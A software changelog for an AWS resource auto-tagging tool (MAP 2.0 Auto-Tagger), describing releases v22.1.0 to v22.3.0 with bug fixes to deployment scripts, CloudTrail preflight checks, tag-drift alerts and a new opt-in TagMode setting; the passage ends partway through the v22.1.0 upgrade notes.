# Changelog

All notable changes to the MAP 2.0 Auto-Tagger.

---

## v22.3.0 — 2026-12-22

**Added (MINOR — upgrade-safe; default behavior unchanged):**

- **Opt-in `TagMode` parameter: keep an existing `map-migrated` tag instead of overwriting it.** New CloudFormation parameter `TagMode` (`always` | `if-missing`, default `always`). The configurator gains **Keep existing map-migrated tags** and the review table shows **Existing map-migrated tag: Overwrite / Keep**. Design: `docs/design-tag-if-missing.md`.
- **Shared live/backfill pre-check.** In `if-missing` the Lambda reads each ARN through the Resource Groups Tagging API (`get_resources`) immediately before tagging. A non-empty `map-migrated` value is left untouched; empty or whitespace-only values count as missing; key matching is case-sensitive. Because the check sits in `_process_event`, it covers live events and the backfill Lambda (same SQS pipeline). In `always` mode no read is performed.
- **Mismatch visibility.** A kept value that differs from this MPE ID logs `EXISTING_MAP_TAG_KEPT arn=… found=… expected=…` and emits `MapAutoTagger/ExistingMapTagKept` (dimension `MpeId`). An identical value logs "already tagged". No alarm is attached to the metric in this release.
- **Fail closed.** A failed read (throttle, access denied, 5xx) goes through the existing classifier and never results in a write; transient failures retry via SQS. An invalid `tag_mode` in the SSM config (manual edit only) is a broken config — classified transient, nothing tagged — never silently coerced to `always`.
- **No new IAM** — `tag:GetResources` is already granted (used by tag-drift detection). Regression tests: `tests/unit/lambda-tag-mode.test.js`.

**Known limitation (accepted by design):** the Tagging API is eventually consistent. A tag set moments earlier by IaC (e.g. Terraform `default_tags`) may not be visible yet, so a just-created resource can still be tagged by the auto-tagger; the IaC re-asserts its value on its next apply. In `if-missing` mode a wrong pre-existing value is preserved, never corrected. See `docs/LIMITATIONS.md`.

**Back-compat:** none for existing deployments. A stack that does not set `TagMode` stays on `always` (template `Default`), and a missing `tag_mode` key in the SSM config also means `always`. Other tags, IAM and scoping are unchanged; org/StackSet mode still has no backfill. The StackSet path inherits the `Default` baked into the per-account template.

**Verification:** unit-tested against the real handler with AWS stubbed, and **live-verified 2026-12-23** on a single-account stack in `eu-central-1` using DynamoDB tables created with their tags: with `TagMode=if-missing` a table already carrying a different `map-migrated` value was preserved (`EXISTING_MAP_TAG_KEPT` logged), a table already carrying this MPE ID logged "Already tagged", and an untagged table was tagged; after updating the live stack to `TagMode=always` (CloudFormation parameter update, SSM config rewritten) a table created with a different value was overwritten.
The org/StackSet path was also **live-verified 2026-12-23**: a configurator-generated multi-account `deploy.sh` (scope ALL, three regions, `TagMode` ticked) rolled out as a StackSet to a multi-account organization — all active accounts deployed in all three regions, suspended accounts reported honestly as `SKIPPED_SUSPENDED_ACCOUNT`. In two separate member accounts a table created with a different `map-migrated` value was preserved and untagged tables were tagged with the StackSet's MPE ID, so the `TagMode` default baked into the per-account template does reach StackSet instances.
**UNVERIFIED:** services other than DynamoDB (the pre-check is service-agnostic, but only DynamoDB was exercised live), flipping `TagMode` through `upgrade.sh`, account-limited (non-ALL) org scope with `if-missing`, and the backfill Lambda with `if-missing`. Not claimed in `docs/COVERAGE.md`.

---

## v22.2.1 — 2026-09-10

**Fixed (PATCH — deploy-time reporting only; no template or runtime change. Regenerate `deploy.sh` from the configurator to pick this up; existing deployed stacks are unaffected):**

- **Multi-account `deploy.sh` reported SUCCESS on a partial or failed StackSet rollout** (customer incident 2026-09-04: a 16-account × 2-region org deploy stuck at 4/32 instances printed "Setup Complete! Auto-tagging is now active across all accounts" and wrote `Result: SUCCESS`; a bucket created 2 days later was still untagged). Four compounding defects in the StackSet wait/report block, the first dating to v19.17:
  1. **Failed-instance detection filtered on the wrong field — the failure branch was dead code.** The query used the top-level StackInstance `Status`, whose enum is only `CURRENT | OUTDATED | INOPERABLE`; `FAILED`/`CANCELLED` exist only in `StackInstanceStatus.DetailedStatus`. The filter could never match, so failed instances just looked "not ready" forever. **Correction to the v22.1.0 notes:** the per-instance `StatusReason` surfacing claimed there (PR #112) sat inside this dead branch and never actually executed — it works for the first time in this release.
  2. **The 1200s timeout fallback flipped any non-empty rollout to SUCCESS.** The CT6-004 fix (#118) covered `TOTAL==0`; `TOTAL>0`-but-incomplete remained a blanket success. A timed-out rollout now resolves `INCOMPLETE` — never SUCCESS — with the exact re-check command.
  3. **Progress counted stack instances but labeled them "accounts"** (16 accounts × 2 regions surfaced as "32 accounts" — the customer's report of an "account count mismatch"). Progress now reports both: `N/M stack instances ready across K account(s)`.
  4. **The report's "Per-Account Status" section echoed a command string instead of executing it — and a mangled one** (broken `\`-escaping produced an un-runnable fragment), so a partial rollout left no artifact naming the failed instances. The report now embeds the executed per-instance table (`Account, Region, DetailedStatus, StatusReason`), on failure as well as success.
  - The wait now polls the StackSet **operation** to a terminal state (`list-stack-set-operations`, the pattern `delete.sh` and the editor flow already used), then classifies instances by `DetailedStatus` — an operation can end `SUCCEEDED` with failed instances under failure tolerance, so failures are counted explicitly. `SKIPPED_SUSPENDED_ACCOUNT` instances are reported as skipped, not failed.
  - **If you deployed multi-account before this fix and trusted the success banner, audit your rollout:** `aws cloudformation list-stack-instances --stack-set-name <StackSet from your deploy report> --region <region> --query 'Summaries[*].[Account,Region,StackInstanceStatus.DetailedStatus,StatusReason]' --output table` — any non-`SUCCEEDED` instance means that account/region has no working tagger (missed tags are not recoverable; redeploy the failed instances promptly).
- **Multi-account deploys silently never ran backfill — and the generated script could die waiting for it** (release-gate findings 32B-5/32B-7, 2026-09-10, first exercised by new gate lanes). The backfill Lambda exists only in the single-account template; neither org template (management or per-account) deploys it. The configurator nevertheless accepted "Tag existing resources" for multi-account deployments, so: (a) pre-existing resources were never backfilled — permanently lost MAP credit with zero error shown; (b) the generated org `deploy.sh` waited on the nonexistent Lambda's log group, where a single unguarded `aws logs filter-log-events` failure (`ResourceNotFoundException`, CLI exit 254) killed the whole deploy under `set -e`. Fixed honestly: the backfill option is now disabled with an explanatory note when multi-account mode is selected (all 7 locales), `includeBackfill` is force-cleared for org configs, the org script no longer emits any backfill wait/report block, and the review table says "Not available for multi-account deployments" instead of claiming it's enabled. The single-account backfill poll gains an `|| true` guard so a transient throttle can no longer kill a legitimate deploy the same way. Workaround for org customers documented in `docs/LIMITATIONS.md` (backfill-enabled single-account deploys per account before the StackSet rollout).
- **Elastic Beanstalk environments were never actually tagged — the first live test of the v22.1.0 env ARN constructor (release-gate finding P27B-BEANSTALK-ENV, 2026-09-11) found the tag permanently lost despite a correct ARN.** RGTA's index does not see a fresh environment for many minutes: the first attempt failed transient ("…Must be Ready", correctly retried), but subsequent RGTA attempts answered `Resource not found for ARN '<env-arn>'` — a spelling absent from `_NOT_FOUND_MARKERS` — so the create-race grace (PR #114) never applied, the message classified permanent-actionable, and the event DLQ'd mid-provisioning. Two fixes: (1) environment ARNs now dispatch natively via `elasticbeanstalk:UpdateTagsForResource` (authorized by the already-granted `elasticbeanstalk:AddTags`) so retries ride environment readiness instead of RGTA indexing lag — applications stay on RGTA, where they tag fine; (2) RGTA's own not-found spelling joins `_NOT_FOUND_MARKERS`, extending the #114 age disambiguation to every RGTA-path service (the "match both spellings" class). Live verification (2026-09-11) found one more layer: Beanstalk applies the accepted call **asynchronously** and the apply can fail silently under the tagger's least-privilege role (an admin caller succeeds — the internal workflow exercises caller permissions beyond the documented tagging actions). The environment-level tag is therefore best-effort attribution; **MAP credit is unaffected** — the environment's cost-bearing resources (EC2/EBS/EIP/SG/ENI/S3) are tagged individually by their own handlers, live-verified end-to-end. Documented in `docs/LIMITATIONS.md` with the manual command.
- **Test-suite hardening (why four defects survived every gate):** the generated bash was never executed by any layer — unit tests grepped the generator source (one asserted the wrong-field query *verbatim*; another asserted the timeout-to-SUCCESS fallback as intended behavior), and the E2E harness deploys StackSets via boto3 with its own correct polling, bypassing `deploy.sh`. New `tests/unit/deploy-script-stackset-wait.test.js` generates the real org `deploy.sh`, gates it with `bash -n`, and executes the extracted wait+report block against a stubbed `aws` CLI across five scenarios (clean rollout, the 2026-09-04 partial failure, timeout-while-running, zero instances, operation FAILED); the two bug-enshrining assertions are replaced. Mutation-verified: reintroducing the wrong-field filter fails the suite.

---

## v22.2.0 — 2026-07-27

**Added (MINOR — safe in-place update; new resources only, no new parameters. Existing deployments pick this up via `upgrade.sh` or a re-run of `deploy.sh`):**

- **IaC tag-drift detection with a loud, actionable alert — and deliberately NO auto-restore.** A customer's `terraform apply` whose provider uses `default_tags`/`tags_all` reconciles each resource's tag set to what the IaC declares — silently stripping the out-of-band `map-migrated` tag the tagger applied. The untag events (`UntagResource`, `UntagResources`, `DeleteTags`, `RemoveTagsFromResource`, `RemoveTags`, `DeleteBucketTagging`) were previously invisible: all sat in `_IGNORE_EVENTS` and the EventBridge rule only matched creation prefixes. Now:
  - A second EventBridge rule (`TagDriftEventRule`) subscribes those six **exact** event names (never prefixes — `Delete*`/`Remove*` prefixes would route every deletion in the account into SQS) into the existing SQS→Lambda pipeline.
  - The Lambda's drift branch filters for `map-migrated` among the removed keys, skips self/peer-tagger principals, **verify-reads** current tag state via `tag:GetResources` (suppressing false alarms when the tag was re-applied), and on confirmed absence logs `TAG_DRIFT_DETECTED` + emits `MapAutoTagger/TagDriftDetected`.
  - The new `TagDriftAlarm` (≥1 in 5 min) notifies through the existing local/central SNS topic; its description carries the customer-side fix — Terraform provider `ignore_tags { keys = ["map-migrated"] }` (or declare the tag in the IaC) — plus a Logs Insights query listing affected ARNs and who removed them.
  - **Auto-restore was researched and rejected** (industry anti-pattern): event-reactive re-tagging ping-pongs with IaC on every apply, and the CloudTrail→EventBridge→Lambda loop sits outside AWS Lambda's recursive-loop detection. Drift processing is alert-only, read-only (plus one metric), always acks (never retries/DLQs — the alarm is the operator signal), and only ever acts on **absence** of our tag.
  - Loop safety: the tagger's own `TagResource` events remain in `_IGNORE_EVENTS` on the creation path; the drift branch's only writes are `PutMetricData` and stdout. No new IAM permissions (`tag:GetResources` + namespaced `PutMetricData` already granted).
  - Configurator Step 1 gains a **"Using Terraform / IaC?"** card with a checkbox ("Customer manages resources with Terraform (or other IaC)") carrying the `ignore_tags` guidance; checking it surfaces a reminder box on the Step 3 download screen (all 7 languages). `docs/INSTRUCTIONS.md` gains a drift-alarm response runbook. Detection limits documented in `docs/LIMITATIONS.md` (best-effort event-name list, VPC-scope caveat).
  - Regression tests: `tests/unit/lambda-tag-drift.test.js` (12 scenarios through the real handler) + `tests/unit/tag-drift-template.test.js` (rule/queue-policy/alarm wiring in both built artifacts).

**Changed (v22.2.0 — UI copy audience fix, same PR):**

- Configurator copy that addressed an internal operator *about* the customer now addresses the reader directly (customers/partners use the configurator themselves): "Customer Prerequisites" → "Prerequisites", "Customer Deployment Instructions" → "Deployment Instructions", and the SCP advisory's "If the customer's organization uses SCPs… The customer must exempt…" → "If your organization uses SCPs… Exempt…". All 7 locales.

---

## v22.1.0 — 2026-07-19

Certified by the full 36-phase release gate at `4b72b9b` (two complete gate runs 2026-07-18/19; zero product blockers after triage — residual FAILs are test-environment artifacts, documented in the gate reports). Highlights: centralized per-region SNS alerts, all six CT6 chaos blockers closed (CT6-002…007), the create-race not-found class fixed, per-account CloudTrail preflight, SCP preflight fixed for role/SSO callers, backfill time-budget + wait-sentinel fixes, delete.sh exit-code fix, and 13 tag-loss handler fixes with a golden-event replay + coverage gate (158/158 handler branches accounted).

**Fixed (v22.1.0 — SCP preflight silently skipped for role/SSO callers, found by the 2026-07-19 release-gate rerun):**

- **`deploy.sh`'s SCP check (tag:TagResources explicit-deny detection) never ran for any caller operating under an assumed role — i.e. most real deployers (SSO, instance roles, cross-account admin roles).** The check passed `aws sts get-caller-identity`'s ARN straight to `iam simulate-principal-policy`; for role sessions that is an STS `assumed-role/.../session` ARN, which the API rejects with `InvalidInput` — swallowed by `2>/dev/null`, leaving `SCP_RESULT` empty and printing "✅ No security policies are blocking the tagging service." An organization whose SCP denies `tag:TagResources` passed preflight and deployed a tagger that could never tag. The batched IAM preflight 20 lines below already converted assumed-role → role ARNs; the SCP check (both single-account and org paths) now shares that `SIM_ARN` derivation. Behaviorally proven: stubbed assumed-role caller + SCP deny → old script passes silently, new script fails preflight with the SCP message. Found by gate check 33-3's first genuine execution (a harness credential bug had masked it in all prior runs). Regression test `tests/unit/preflight-scp-arn.test.js`.

**Fixed (v22.1.0 — build hardening, same PR):**

- **`npm run verify` now parses the built inline JS bundle.** A backtick inside a JS comment in any `src/` file silently terminates the template literal it lands in at build time, breaking every configurator function while all source-level tests stay green (this PR's first revision did exactly that — caught only by a live browser probe). The verify gate now `new Function()`s the whole bundle.

**Fixed (v22.1.0 — delete.sh false-failure exit code, found by the 2026-07-18 release gate):**

- **A fully successful `delete.sh` run exited 1 whenever "also delete CloudWatch logs" was selected.** The script's final line was a bare `[ "$DELETE_LOGS" != "true" ] && echo "...(audit history)"` — with log deletion enabled the test is false, the `&&` list short-circuits with status 1, and since it is the last command that becomes the whole script's exit code. Every log-deleting delete printed "✅ Delete complete" and then reported failure to any caller checking `$?` (CI wrappers, customer automation). Rewritten as an `if` statement (always ends status 0). Deletes with log deletion *disabled* were unaffected, which is why this survived: the E2E suite's delete checks ran with logs retained.

**Fixed (v22.1.0 — backfill wait always timed out, found by the 2026-07-18 release gate):**

- **`deploy.sh`'s backfill wait never saw the completion sentinel and always spun to its 1200s timeout.** The wait polls the backfill Lambda's log group for "Backfill complete" — but anchored the CloudWatch `--start-time` at the *wait loop's* start. The backfill custom resource runs *during* stack creation, so its completion line is usually emitted before the stack wait returns and the loop begins; the anchor filtered the already-written line out, and every backfill-enabled deploy reported a timeout for a backfill that had long finished (and burned 20 idle minutes doing it). The anchor is now `SCRIPT_START_MS`, captured at script start, in both the single-account and org deploy paths.

**Fixed (v22.1.0 — multi-mode deploy could include a stray single-mode region, follow-up to CT6-006):**

- **Switching deploy mode from single-account to multi-account could silently carry a region the validator never saw.** `getConfig()`'s multi-account branch collected every `.region-select` on the page — including the single-account list, which mode-switching hides but never clears. A region picked in single mode then leaked into the multi-account deploy's region set, while the MPE-length validator (`maxMpeLenForConfig()`, which correctly reads only the multi list) never accounted for it — so a long stray region could re-open the exact CT6-006 IAM role-name overflow in that one region. The multi-account branch is now scoped to `#regionList` only, making the validator and the deployed config read the same selector. Found by post-merge adversarial review of #115.

**Fixed (v22.1.0 — backfill 15-min timeout stalled stack creation, release-gate 32B-5/32B-7):**

- **A long backfill window could permanently stall stack creation.** With an old `agreementStartDate` and the full event-type list, the backfill custom-resource Lambda's CloudTrail sweep exceeded its hard 900s timeout. The process was killed *before* the CloudFormation callback was delivered, so CFN retried the custom resource 3× and the whole stack creation hung until manual intervention (reproduced twice in the release gate, org-mode deploys). The backfill now runs under an explicit time budget derived from the Lambda's real remaining time: lookups stop with reserved runway for the SQS enqueue loop and the CFN response, the enqueue loop has its own later cutoff, and a cut-off run responds `SUCCESS` with a `PARTIAL` flag in the CFN Reason (naming how many event types were cut off and how many found events weren't enqueued) so operators know a manual tag sweep may be needed. Backfill is best-effort by design — a truncated backfill that responds beats a complete one that never does.

**Fixed (v22.1.0 — broken day-2 config silently lost tags, CT6-005):**

- **A malformed or unreachable SSM config silently lost every in-window tag.** Scoping correctly fails closed when `/auto-map-tagger/<mpe>/config` is unreadable, unparseable, or day-2-edited into an invalid state (missing `mpe_id`, mangled `agreement_start_date`) — nothing tags, which is right. But the affected events were **acked as skipped**: no retry, no DLQ, no alarm — the customer's config typo cost them every tag until someone noticed by accident. Broken-config events now classify **transient**: SQS redelivers (a config fixed within the ~15-min retry budget loses nothing), and if the config stays broken the events exhaust into EventDLQ and the DLQ alarm fires — the operator signal that was missing. Fix the config, then redrive the DLQ to recover the tags. Tagging stays fail-closed throughout. Note: while a config is broken, *all* in-scope-window events accumulate in the DLQ by design — the alarm firing loudly is the point; drain by redriving after the fix. Genuinely out-of-scope / out-of-window events under a *healthy* config are still acked silently (no new DLQ noise).

**Fixed (v22.1.0 — create-race not-found misclassification, CT-suite parallel fleet run 2026-07-18):**

- **Resources whose tag call raced their own provisioning stayed permanently untagged.** Under burst load (100 DynamoDB tables created at once, gate check `P3-C11-DDB`), the tagger's `TagResource` fired seconds after `CreateTable` while tables were still `CREATING`; DynamoDB returned `ResourceNotFoundException: Requested resource not found`, which the classifier treated as permanent-ignorable ("resource deleted, skip silently") — no retry, no alert, tag permanently lost (7/100 tables in the run; confirmed live: tables ACTIVE, zero tags). The same not-found-while-provisioning shape exists for other services' not-found codes in the ignorable list (`DBInstanceNotFound`, `InvalidVolume.NotFound`, …). Not-found errors are now disambiguated **by event age**: within 10 minutes of the CloudTrail `eventTime` they classify transient (SQS redelivers; the retry lands once provisioning settles), past it they classify permanent-ignorable (genuinely deleted, ack silently). A missing/unparseable `eventTime` takes the safe branch (retry). The 10-min grace deliberately sits below the 15-min SQS receive lifetime (5 × 180s) so genuinely-deleted resources still age out and get acked *before* exhausting redelivery — deletions never reach the DLQ or fire the alarm. Regression-tested by executing the real classifier through the age matrix (`tests/unit/lambda-create-race.test.js`). Same bug class as `P1-ECACHE-CL` below; this closes the remaining not-found siblings.

**Fixed (v22.1.0 — delete-form MPE-ID truncation, regression since PR #94):**

- **Deleting a deployment whose MPE ID is longer than 10 characters, using the FIRST (and often only) row of the delete form's "specific MPE" scope, silently deleted nothing.** PR #94 (2026-04) removed the 10-character `maxlength` limit so MPE IDs up to 44 characters could be entered — but it only fixed the JS template used when a customer clicks "add another MPE" for a *second* row. The static HTML row baked into the page for the *first* row still had `maxlength="10"`, so any customer typing a longer MPE ID there had it silently truncated. The generated `delete.sh` then scoped to a `map-auto-tagger-mig<truncated>` stack name that matched nothing, exited successfully having deleted nothing, and gave no indication the real deployment survived. Found via the 2026-07-16 release-gate run (`32B-2/3/6/8/10/11`) — traced to the generated script's `SCOPE_MPES` value, then to two markup copies of this input having drifted apart. Fixed the static copy to match; added a regression test asserting both copies (and the built artifact) stay in sync.

**Fixed (v22.1.0 — org/StackSet CloudTrail blind spot, customer incident 2026-07-16):**

- **Multi-account (org/StackSet) deploys could silently deploy into an account with no CloudTrail coverage — zero tags, zero errors, forever.** `deploy.sh`'s Step 1 preflight ran `aws cloudtrail describe-trails` with the *caller's* credentials, i.e. only in the management account where the script runs. It never checked the StackSet *target* (linked) accounts, where the actual tagger Lambda + EventBridge rule get deployed. A linked account with no local trail and no org trail shadowing one in would get a fully "successful" CloudFormation deploy — Lambda, SQS, EventBridge rule, SSM config all created — but the EventBridge rule (which matches `AWS API Call via CloudTrail` events exclusively) would never receive a single event. No DLQ message, no alarm, no log entry: there's nothing to fail on if the trigger never fires. Reported live by a customer (3 linked accounts, 2 regions) after a clean delete + redeploy still tagged nothing in ap-southeast-1.
  - **Fix:** the existing `PreflightFunction` custom resource — already deployed into every target account (single-account stack or StackSet instance) and already gating `AutoTaggerFunction`'s creation via `DependsOn` — now also checks CloudTrail coverage locally, in that account and region, before the tagger Lambda is created. `describe_trails(includeShadowTrails=True)` + `get_trail_status` from inside the target account transparently sees a local trail, a multi-region trail homed elsewhere, or an AWS Organizations trail shadowed in from the management account — no org-trail special-casing needed, and no extra credentials required. If no trail is actively logging that region, stack creation fails immediately with a clear reason instead of silently succeeding.
  - **Scope:** the check runs on `Create` only (matching the existing peer-conflict preflight's upgrade-detection behavior) — it validates new deployments, not in-place updates to already-running taggers.
  - New `PreflightRole` IAM grant: `cloudtrail:DescribeTrails`, `cloudtrail:GetTrailStatus` (read-only, `Resource: '*'` — CloudTrail does not support resource-level scoping for these actions).
  - **Separately investigated in the same incident:** the customer also reported zero SNS emails, including the initial subscription-confirmation email. Traced the org deployer's `ensure_central_topics()` — the `sns.subscribe()` call there is unconditional on `alert_email` being set and runs at deploy time, independent of CloudTrail or any tagging activity; since the StackSet resources deployed successfully, this code path executed without error. This is **not the same bug** and is not fixed here — most likely explanation is an AWS-side email suppression/opt-out on that address (silently drops confirmation sends with no API-visible error). Flagged for the customer to check `aws sns list-subscriptions-by-topic` for a `PendingConfirmation` entry.
  - **`deploy.sh` now surfaces the actual failure reason for a failed StackSet instance**, not just a count. Previously "❌ N account(s) failed. Check CloudFormation StackSet for details." forced a separate console/CLI dig; it now queries `StatusReason` per failed/cancelled instance and prints it inline (e.g. the CloudTrail preflight's message above), per account and region.
  - **Regression tests:** `tests/unit/preflight-cloudtrail.test.js`, `tests/unit/preflight-cloudtrail-behavior.test.js`, `tests/unit/deploy-script.test.js`.
**Fixed (v22.1.0 — CT6 preflight gaps, chaos-test blockers CT6-006 + CT6-007):**

- **Long MPE IDs deployed fine from the UI, then died in CloudFormation with `ROLLBACK_COMPLETE` (CT6-006, S1).** #96 raised the MPE field's MaxLength 20→44 without auditing the names derived from it: `map-auto-tagger-backfill-mig<id>-<region>` overflows AWS's 64-char IAM RoleName limit region-dependently (ap-northeast-2 caps the user-entered ID at 21 chars with backfill on; us-east-1 at 26). The configurator now computes the exact cap for the selected regions/options (backfill on/off, org deploy role) and rejects the ID at validation time with the actual limit in the error message (all 7 locales), instead of letting the deploy fail mid-CloudFormation.
- **`deploy.sh`'s competing-tagger preflight was blind to StackSet-deployed peers (CT6-007, S2).** The preflight matched only `map-auto-tagger-*` stack names, but a tagger that arrives via StackSet AutoDeployment is named `StackSet-map-auto-tagger-<mpe>-<uuid>` — invisible to the check, so a second scope=ALL tagger could pass preflight and race the incumbent on every CloudTrail event (last-writer wins on the tag value). The preflight now also matches the `StackSet-` prefix and strips the instance-name UUID before the peer's SSM config lookup (the same strip the runtime peer detector needed in PR #85).
**Fixed (v22.1.0 — org migration silently deployed nothing, CT6-004 S0):**

- **The documented org-mode v21→v22 migration left ZERO taggers org-wide while printing "Setup Complete!".** Three compounding defects, all fixed:
  1. **Docs omission:** `INSTRUCTIONS.md`'s StackSet-removal steps deleted the stack instances and the StackSet but not the management-account admin stack (the parent that creates the StackSet); the adjacent "IAM roles are never touched" note conflated the admin *stack* with the admin *roles*, reinforcing the omission. The migration steps now include the admin-stack deletion and spell out the distinction.
  2. **Swallowed no-op update:** with the admin stack surviving, `deploy.sh`'s `update-stack` on an identical template returned "No updates are to be performed" — silenced by `>/dev/null 2>&1 || true`. CloudFormation only re-invokes the StackSet-creating custom resource on a property change, so the run deployed nothing. The no-op is now detected and **fails the deploy** with the exact delete-then-rerun remediation; other `update-stack` errors also fail instead of passing silently.
  3. **Zero-instance poll fall-through:** the StackSet wait needed `TOTAL>0` to declare success and `FAILED>0` to declare failure, so `TOTAL==0` (StackSet deleted, or targets empty) fell through to a catch-all that flipped it to SUCCESS after 1200s. Zero instances after the wait is now a loud failure naming the StackSet.
  - Validated workaround for stacks already in this state (unchanged): delete the leftover admin stack in the management account, re-run `deploy.sh`.

**Fixed (v22.1.0 — phase-27 verification sweep, 7 extractor bugs + 2 alert-noise paths, all live-verified against real captured CloudTrail events 2026-07-15):**

- **Redshift clusters were never tagged — the universal ARN scan tagged the wrong resource.** The real `CreateCluster` response carries `clusterNamespaceArn`; the suffix-match scan picked it up before the dedicated cluster branch could run, and namespaces reject tagging entirely → permanent-actionable alert + untagged cluster, every time. The Redshift branch now runs as an early exit ahead of the scans. (`P27C-REDSHIFT-CLUSTER`)
- **GameLift fleets: the scan tagged the fleet's *script* instead of the fleet.** `fleetAttributes` nests both `scriptArn` and `fleetArn`, and the allowlist iterates `scriptArn` first; additionally the dedicated branch expected PascalCase `FleetAttributes` while the real event is camelCase. Fleet branch hoisted to an early exit with `ci_get`. (`P27D-GAMELIFT-FLEET`)
- **EC2 Capacity Reservations silently skipped** — the ARN sits two levels deep under the `CreateCapacityReservationResponse` XML wrapper, beyond both scans' 1-level depth. Dedicated branch added. (`P27B-EC2-CAPRES`)
- **EC2 `CreateSnapshots` (plural, multi-volume) silently skipped** — snapshot IDs sit at `CreateSnapshotsResponse.snapshotSet.item` (dict for one, list for several), no ARN field. Multi-resource extractor added. (`P27B-EC2-SNAPSHOTS`)
- **EC2 `CopySnapshot` silently skipped** — flat response with `snapshotId` only, no ARN field. Constructed like `CreateSnapshot`. (`P27B-EC2-COPYSNAP`)
- **DynamoDB restore events ship `responseElements: null`** — the `tableDescription.tableArn` path never fired for `RestoreTableFromBackup`/`RestoreTableToPointInTime`. Falls back to constructing the ARN from `requestParameters.targetTableName`. (`P27B-DDB-RESTORE`)
- **Elastic Beanstalk `CreateEnvironment` also ships `responseElements: null`** — ARN now constructed from `applicationName` + `environmentName`. (`P27B-BEANSTALK-ENV`)
- **Alert-noise fixes for two documented-untaggable resources:** IoT `CreateThing` (AWS rejects `thing` in TagResource) moved to `_IGNORE_EVENTS`, and Glue `CreateTable` (tables taggable at creation only) now deliberately skips — both previously DLQ'd + SNS-alerted on every creation despite being known, documented gaps. No tag was ever possible for either.
- All seven extractor fixes land with **golden-event regression tests replaying the real captured CloudTrail fixtures** (`tests/fixtures/`, credentials scrubbed) through the actual extractor code.
- **Two more provisioning-lag transient markers** (found by the post-fix gate rerun once the extractor fixes let these events reach the tag call at all): DynamoDB restores return `ResourceInUseException: Table is being used` and Elastic Beanstalk environments return `...invalid state for this operation. Must be Ready` during their launch windows — both previously routed permanent-actionable (one alert, no retry, no tag). Both now retry via SQS redelivery, which succeeds once provisioning settles.

**Fixed (v22.1.0 — Fargate/ECS RunTask silent tag loss):**

- **Standalone ECS/Fargate tasks were never tagged.** `RunTask` was subscribed (EventBridge rule + SQS delivery worked), but the Lambda had no RunTask extractor and the universal ARN scan cannot reach the task ARN — it lives in a **list** (`responseElements.tasks[].taskArn`), and the scan only walks top-level keys plus one-level dicts. `extract_arn` returned None → silent drop, no DLQ, no alert. Because Fargate billing attributes to *tasks* (not services), the already-working `CreateService` tagging never covered Fargate spend. Surfaced via a customer billing analysis (~$86–200/mo untagged Fargate spend). A dedicated multi-resource extractor now tags every task in the event (a single `RunTask --count N` call launches N tasks). Landed with a real captured CloudTrail fixture (golden-event test), per the #102 event-shape-drift lesson. **UNVERIFIED** pending live end-to-end tag observation — tracked in COVERAGE.md.
  - **Scope boundary (verified empirically):** ECS *service-scheduler* task launches do NOT emit a customer-visible `RunTask` CloudTrail event — a `desiredCount=1` service ran for 25+ minutes producing zero RunTask events. Service-launched Fargate tasks therefore cannot be tagged by any event-driven tagger; customers must set `--propagate-tags SERVICE` on their services. New LIMITATIONS.md section "Fargate tasks launched by ECS services need `propagateTags`".
- **New CI gate: subscription parity** (`audit_handler_coverage.py --parity`). The class behind the RunTask gap: an event subscribed in `src/js/services/*.js` with no `lambda-handler.py` branch was invisible to every existing check (the coverage audit only inventories explicit `event_name ==` branches). CI now fails on any subscribed event that has no dedicated extractor, is not in `_IGNORE_EVENTS`, and is not consciously baselined in `.github/subscription_parity_baseline.txt` as universal-scan-reliant (65 events baselined at introduction).

**Fixed (v22.1.0 — release-gate 2026-07-14 findings):**

- **ElastiCache clusters created shortly before the tagger fired stayed permanently untagged.** The tag call (`AddTagsToResource`) landing ~30s after `CreateCacheCluster` can hit `CacheClusterNotFoundFault` while the cluster is still provisioning. That error code wasn't in the transient-marker list, so the classifier routed it permanent-actionable — one alert, zero retries, resource never tagged (live-traced via CloudTrail, gate check `P1-ECACHE-CL`). `CacheClusterNotFoundFault` is now classified transient and retries through SQS redelivery, which succeeds once provisioning settles.
- **CloudWatch dashboards were never tagged — wrong ARN shape.** The handler built `arn:aws:cloudwatch:<region>:<account>:dashboard/<name>`, but real dashboard ARNs are account-global with an **empty region segment** (`arn:aws:cloudwatch::<account>:dashboard/<name>`). The native `cloudwatch:TagResource` call targeted an identifier that matches no resource, so every dashboard stayed untagged (gate check `P1-CW-DASH`, confirmed live via `get-dashboard`). The region segment is removed.
- **Generated `delete.sh` no longer contains log-group-deletion code when "delete logs" is unchecked.** Previously the CloudWatch-Logs deletion block was always emitted and only disarmed by a `DELETE_LOGS=false` variable at the top of the script — one edited line away from destroying audit history the customer chose to keep. The configurator now omits the block entirely unless log deletion was selected (gate check `16D-3`).

**Added (PR #108 — v22.1.0):**

- **Centralized SNS alerting for multi-account deployments.** Previously every account × region got its own SNS alert topic + email subscription — a large org deploy generated 150+ subscription-confirmation emails, each needing a manual click (reported by ngjinshan from a live org deploy). Now the org deployer Lambda creates **one central alert topic per deployed region** in the management account (`auto-map-tagger-alerts-central-<mpe>`) with a single email subscription per region, and per-account CloudWatch alarms publish cross-account to the same-region central topic. Per-region (not one global topic) because CloudWatch alarm actions support cross-*account* SNS targets but **not cross-*region*** ones — a single-region central topic would silently break every alarm in other regions.
  - New per-account CFN parameter `CentralAlertAccountId` (default `''`): when set, alarms target `arn:aws:sns:<own-region>:<central-account>:auto-map-tagger-alerts-central-<mpe>` instead of creating a local topic. Single-account deployments leave it empty — behavior unchanged.
  - The central topic's publish grant for `cloudwatch.amazonaws.com` is **scoped to the customer's organization** via an `aws:SourceOrgID` condition (an unconditioned service-principal grant would let any AWS account's alarms publish into the customer's ops email — topic names are guessable).
  - The `-central-` name segment avoids a `TopicName` collision with the local topic when the customer follows the documented LIMITATIONS.md pattern of additionally deploying single-account into the management account.
  - Central topics are created/deleted by the org `DeployFunction` (idempotent `sns:create_topic`), not as CFN resources, so they exist in every deployed region.

**Fixed (PR #108 — v22.1.0):**

- **Alert topic was silently undeliverable (CT6-003).** The local per-account alert topic was encrypted with the AWS-managed `alias/aws/sns` KMS key. CloudWatch cannot be granted `kms:GenerateDataKey` on an AWS-managed key, so **every alarm action against the topic failed silently** — 0 alert deliveries in v21.x and v22.0.0 regardless of subscription state. The managed-key encryption is removed; alarm→topic delivery works again. (Found in the CT6 chaos test; the release gate's `40-SNS-1` check guards the regression.)

**Upgrade classification (v22.1.0):**

> **Single-account:** upgrade-safe — `upgrade.sh` or re-run `deploy.sh`. The new parameter defaults to `''` (local topic, unchanged behavior) and the CT6-003 fix applies on update.
>
